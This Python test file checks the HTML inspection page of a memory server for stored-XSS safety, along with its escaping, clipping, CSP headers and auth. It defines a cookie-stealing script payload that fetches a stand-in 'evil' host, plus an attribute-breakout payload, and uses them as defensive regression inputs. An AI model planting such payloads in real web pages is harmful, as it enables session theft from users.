"""R7-C3: read-only memory inspection page.

The renderer is pure, so the security tests are pure too — hostile text goes
straight into `_render_inspect` with no DB and no server.

Read this before changing the renderer: every value on the inspection page is
stored, untrusted text. A fact whose body is
`<script>fetch('//evil/'+document.cookie)</script>` is a perfectly legal fact,
and the API elsewhere labels this exact content `stored_untrusted`. The
`TestEscaping` class below is the regression net for that. If you add a field
to the page, add an escaping test for it in the same commit.
"""
from __future__ import annotations

import os
from datetime import datetime, timezone

import pytest

os.environ.setdefault("SAGE_DSN", "postgresql://sage_app@localhost/sage")

from sage_mcp_server import (  # noqa: E402
    INSPECT_CSP,
    INSPECT_TEXT_PREVIEW,
    _esc,
    _preview,
    _render_inspect,
    _table,
)

XSS = "<script>fetch('//evil/'+document.cookie)</script>"
TS = datetime(2026, 8, 2, 11, 4, 17, tzinfo=timezone.utc)


def _data(**overrides) -> dict:
    """A fully-populated render payload; override one key per test."""
    data = {
        "profile_doc": "Prefers Postgres over pluggable backends.",
        "profile_doc_updated_at": TS,
        "counts": [{"fact_type": "preference", "status": "active", "n": 12}],
        "recent": [{
            "text": "Do not refactor the auth module before the mobile cutover.",
            "fact_type": "instruction", "source": "consolidate",
            "confidence": 0.9, "created_at": TS,
        }],
        "superseded": [{
            "text": "Do not refactor the auth module.",
            "superseded_by": "0d9f1e2a-0000-4000-8000-000000000001", "created_at": TS,
        }],
        "topics": [{
            "title": "GRC pipeline", "summary": "Framework-agnostic control mapping.",
            "n_records": 7, "updated_at": TS,
        }],
        "checkpoint": {
            "last_message_created_at": TS, "records_since_topic_update": 3,
            "records_since_profile_update": 18, "updated_at": TS,
        },
    }
    data.update(overrides)
    return data


class TestEsc:
    def test_escapes_angle_brackets(self):
        assert _esc("<b>") == "&lt;b&gt;"

    def test_escapes_quotes_both_kinds(self):
        # Values land in element text today, but escaping quotes means a future
        # edit that moves one into an attribute cannot silently open a hole.
        out = _esc("\"x\" 'y'")
        assert '"' not in out and "'" not in out

    def test_none_renders_as_dash_not_the_word_none(self):
        assert _esc(None) == "—"

    def test_non_strings_are_stringified(self):
        assert _esc(42) == "42"


class TestPreview:
    def test_clips_and_ellipsizes(self):
        out = _preview("x" * (INSPECT_TEXT_PREVIEW + 50))
        assert out.endswith("…")
        assert len(out) == INSPECT_TEXT_PREVIEW + 1

    def test_clips_before_escaping_so_the_limit_counts_source_chars(self):
        # Clipping after escaping would cut a fact full of "<" four times
        # shorter than one without, since each becomes "&lt;".
        out = _preview("<" * INSPECT_TEXT_PREVIEW)
        assert out.count("&lt;") == INSPECT_TEXT_PREVIEW
        assert not out.endswith("…")

    def test_escapes_short_text(self):
        assert "<script>" not in _preview(XSS)

    def test_empty_and_none_render_a_placeholder(self):
        assert "(empty)" in _preview("")
        assert "(empty)" in _preview(None)


class TestTable:
    def test_empty_rows_render_placeholder_not_an_empty_table(self):
        out = _table(["a"], [], empty="Nothing here.")
        assert "<table>" not in out and "Nothing here." in out

    def test_headers_are_escaped(self):
        assert "<script>" not in _table([XSS], [["x"]], empty="")


class TestEscaping:
    """Every rendered field must survive hostile stored text."""

    @pytest.mark.parametrize("field,payload", [
        ("profile_doc", XSS),
        ("counts", [{"fact_type": XSS, "status": XSS, "n": 1}]),
        ("recent", [{"text": XSS, "fact_type": XSS, "source": XSS,
                     "confidence": 1.0, "created_at": TS}]),
        ("superseded", [{"text": XSS, "superseded_by": XSS, "created_at": TS}]),
        ("topics", [{"title": XSS, "summary": XSS, "n_records": 1, "updated_at": TS}]),
    ])
    def test_no_executable_script_reaches_the_page(self, field, payload):
        page = _render_inspect(_data(**{field: payload}))
        assert "<script>" not in page
        assert "document.cookie" not in page or "&lt;script&gt;" in page
        # The payload must still be *visible* — escaped, not dropped. An
        # operator debugging a poisoned memory needs to see what it says.
        assert "&lt;script&gt;" in page

    def test_attribute_breakout_payload_is_neutralised(self):
        page = _render_inspect(_data(profile_doc="\" onload=\"alert(1)"))
        assert 'onload="alert(1)"' not in page
        assert "&quot;" in page


class TestRenderStructure:
    def test_renders_a_complete_document(self):
        page = _render_inspect(_data())
        assert page.startswith("<!doctype html>")
        assert page.rstrip().endswith("</html>")

    def test_contains_every_section(self):
        page = _render_inspect(_data())
        for heading in ("Profile doc", "Topic tracks", "Record counts",
                        "Recent active facts", "Supersede chain",
                        "Consolidation checkpoint"):
            assert heading in page, f"missing section: {heading}"

    def test_contains_no_javascript_at_all(self):
        # Nothing legitimate for injected script to hide among.
        page = _render_inspect(_data())
        assert "<script" not in page.lower()
        assert "javascript:" not in page.lower()
        assert "onerror" not in page.lower() and "onclick" not in page.lower()

    def test_empty_profile_explains_itself(self):
        page = _render_inspect(_data(profile_doc=""))
        assert "No profile doc yet" in page

    def test_missing_checkpoint_explains_itself(self):
        page = _render_inspect(_data(checkpoint=None))
        assert "worker has not run" in page

    def test_renders_with_every_section_empty(self):
        # A brand-new profile must not 500 the page.
        page = _render_inspect({
            "profile_doc": "", "profile_doc_updated_at": None, "counts": [],
            "recent": [], "superseded": [], "topics": [], "checkpoint": None,
        })
        assert page.startswith("<!doctype html>")

    def test_renders_from_a_completely_absent_payload(self):
        # Defensive: .get() defaults must hold if a caller omits keys.
        assert _render_inspect({}).startswith("<!doctype html>")


class TestCspConstant:
    def test_blocks_everything_by_default(self):
        assert "default-src 'none'" in INSPECT_CSP

    def test_allows_no_script_source(self):
        # style-src 'unsafe-inline' is required for the one <style> block;
        # there must be no script-src allowance of any kind.
        assert "script-src" not in INSPECT_CSP
        assert "unsafe-eval" not in INSPECT_CSP


# ── Integration (requires SAGE_TEST_DSN / SAGE_SCHEMA_DSN; skips otherwise) ──


def test_inspect_requires_auth(client, auth_headers):
    # auth_headers is unused but pulls in the skip guard — the `client` fixture
    # alone would boot the app's DB pool and error instead of skipping.
    assert client.get("/api/v1/inspect").status_code == 401


def test_inspect_returns_html_with_security_headers(client, auth_headers):
    resp = client.get("/api/v1/inspect", headers=auth_headers)
    assert resp.status_code == 200
    assert resp.headers["content-type"].startswith("text/html")
    assert resp.headers["content-security-policy"] == INSPECT_CSP
    assert resp.headers["x-content-type-options"] == "nosniff"
    assert resp.headers["cache-control"] == "no-store"
    assert resp.text.startswith("<!doctype html>")


def test_stored_xss_fact_is_escaped_end_to_end(client, auth_headers):
    """The full path: store hostile text, then render it."""
    client.post(
        "/api/v1/memory/store",
        headers=auth_headers,
        json={"text": XSS, "embedding": [0.1] * 384, "fact_type": "concept"},
    )
    page = client.get("/api/v1/inspect", headers=auth_headers).text
    assert "<script>" not in page
    assert "&lt;script&gt;" in page
